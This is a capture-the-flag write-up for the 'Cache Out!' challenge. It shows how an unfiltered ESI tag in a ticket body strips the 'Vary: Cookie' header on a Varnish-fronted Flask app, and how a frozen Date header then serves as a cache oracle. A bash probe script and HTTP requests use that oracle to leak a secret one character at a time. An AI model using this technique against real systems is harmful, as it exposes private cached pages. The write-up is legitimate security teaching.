# Cache Out!

> We have made a new ticketing system for beta testing our brand new app. We even used the latest cache features to make the whole thing faster than ever.

## Summary

black box, Varnish 7.6 in front of a Flask ticket desk. every escalated ticket gets opened by the admin bot on /admin/review/<id>, that page runs a "similar issues" lookup with my subject against the verified tickets, and Varnish only keeps a review that matched. one ESI tag in the body kills the `Vary: Cookie`, anyone can read the bot's copy after that, and a frozen `Date` tells stored or not stored. flag = the subject of a verified ticket, prefix match, so one ticket and one escalation per character

![docs](img/cache-out/screen1.png)

## Recon

`Server: gunicorn` and `Via: 1.1 ... (Varnish/7.6)` on every answer, `Age` and `X-Varnish` stripped

small app: register (each user gets an organization), dashboard, new ticket, ticket page, and an "Escalate to moderators" button that hands back a review reference

```text
Review reference (staff only): /admin/review/6bf7254a-b363-440d-bd96-f7b18138c326
```

/docs is long, more or less the spec of the chall. what i framed in red up there is the core of it, and a bit higher there's this about the body

```html
The body accepts HTML and is displayed as submitted on the ticket page. Inline
fragments in the body are assembled by the edge when the page is served.
```

"assembled by the edge" on a Varnish box means ESI. first try, `<esi:include>` in a body. refused at creation

```html
<p class="error">Remote fragment includes are disabled.</p>
```

docs also claim only admins open /admin/review/<id>, everybody else bounced to login. wrong, the page answers 200 to anyone, a placeholder where the panel should be

```html
<h3>Similar human-verified tickets</h3>
<div class="empty-state">
    Matches are checked against the internal issue tracker during review.
</div>
```

anyone reads any review, the bot opens the same url, and its copy is kept when the subject matches. what's in the cache key then? url alone and i read the bot's copy

## The cache oracle

no Age header, so how do i even see a hit? Varnish keeps the backend `Date` inside the stored object, a hit comes back with the date of the original fetch. two GETs on the same /docs?v= 8 s apart

```http
HTTP/1.1 200 OK
Server: gunicorn
Date: Sat, 19 Dec 2026 12:12:11 GMT
Cache-Control: public, max-age=300
Via: 1.1 46e994fa1603 (Varnish/7.6)
```

```http
HTTP/1.1 200 OK
Server: gunicorn
Date: Sat, 19 Dec 2026 12:12:11 GMT
```

same Date, hit. i did it again on another /docs url with ten different Host headers, all ten carried the Date of the first one, key = url, nothing else

except review pages come with `Vary: Cookie`, stored or not the bot's copy stays behind its own cookie

```http
Cache-Control: private, no-store
Vary: Cookie
Set-Cookie: session=<redacted>; HttpOnly; Path=/; SameSite=Lax
```

`<esi:include` is all the filter hunts, the other ESI tags walk through. one in the body, `<esi:comment text="n"/>` for me, and the response changes shape: Varnish parses the page, the tag vanishes, `Vary: Cookie` and `Set-Cookie` go with it

![ticket with the esi tag](img/cache-out/screen2.png)

escalated that ticket, waited, then opened its review, and the Date isn't mine

![cached review headers](img/cache-out/screen3.png)

escalation left at 16:55:39, 16:55:45 is the bot. my two GETs a bit after 16:56, 9 s apart, both got its copy. `private, no-store` on a stored object lol, the VCL decides on something else than that header

![two GETs same Date](img/cache-out/screen4.png)

random subject now, the Date moves at each GET, never stored

```http
Date: Sat, 19 Dec 2026 12:55:39 GMT
```

```http
Date: Sat, 19 Dec 2026 12:55:48 GMT
```

it doesn't stay long either, a review stored at 16:50:43 still served at 16:52:29, gone at 16:53:13, two minutes give or take, the read has to come soon after the bot

what does the match accept? a prefix of the verified subject, case sensitive (`Flag` no), no LIKE or regex jokers (`fl_g`, `fl%g`, `fl[a-z]g`, `fl.g`, all no), spaces at both ends trimmed when the ticket gets saved, `flag ` is just `flag`

## Exploitation

one probe = one ticket in my org, guessed prefix as subject, ESI tag in the body, escalate, read its review. what counts as a hit? two GETs 5 s apart that agree on the Date, and that Date at least 4 s older than the first GET, that's the test in my bash

```bash
B=http://136.71.2.216:6014
probe() {
  local subj="$1" id d1 d2 t0
  id=$(curl -s -i -b jar.txt -X POST "$B/tickets/new" \
        --data-urlencode "subject=$subj" \
        --data-urlencode 'body=<p>Search panel check.</p><esi:comment text="n"/>' \
       | grep -i '^Location:' | sed 's#.*/tickets/##' | tr -d '\r')
  curl -s -o /dev/null -b jar.txt -X POST "$B/tickets/$id/report"
  for r in 38 17 20; do
    sleep $r
    t0=$(date -u +%s)
    d1=$(curl -s -i "$B/admin/review/$id" | grep -i '^date' | sed 's/^Date: //I' | tr -d '\r')
    sleep 5
    d2=$(curl -s -i "$B/admin/review/$id" | grep -i '^date' | sed 's/^Date: //I' | tr -d '\r')
    if [ "$d1" = "$d2" ] && [ $((t0 - $(date -u -d "$d1" +%s))) -ge 4 ]; then
      echo "hit  $subj"; return
    fi
  done
  echo "miss $subj"
}
```

first batch on answers i already knew: the known prefix, two first chars, a random word, and four prefixes of tickets i escalated myself an hour earlier

![oracle log](img/cache-out/screen5.png)

`age` = how much older than my first GET the Date is, `same=y` = the two GETs agree

from there it loops, longest prefix with a hit, next characters in parallel with the prefix itself as positive control in the same batch, keep the hit, next position. control says miss, whole batch in the bin

```text
flag{
flag{c
...
flag{...}
```

## Steps to reproduce

1. register, session cookie in jar.txt
2. ticket with the prefix to test as subject and an ESI tag in the body

```http
POST /tickets/new HTTP/1.1
Host: 136.71.2.216:6014
Content-Type: application/x-www-form-urlencoded
Cookie: session=<mine>

subject=flag%7Bc&body=%3Cp%3ESearch+panel+check.%3C%2Fp%3E%3Cesi%3Acomment+text%3D%22n%22%2F%3E
```

3. escalate with `POST /tickets/<id>/report`, the answer gives /admin/review/<id>
4. 38 s later, GET /admin/review/<id> twice, 5 s apart, no cookie. same Date on both and older than the first GET = the bot's copy got stored, the subject is a prefix of the verified ticket
5. one more character, the known prefix in each batch as control, again until nothing extends, then close with `}`
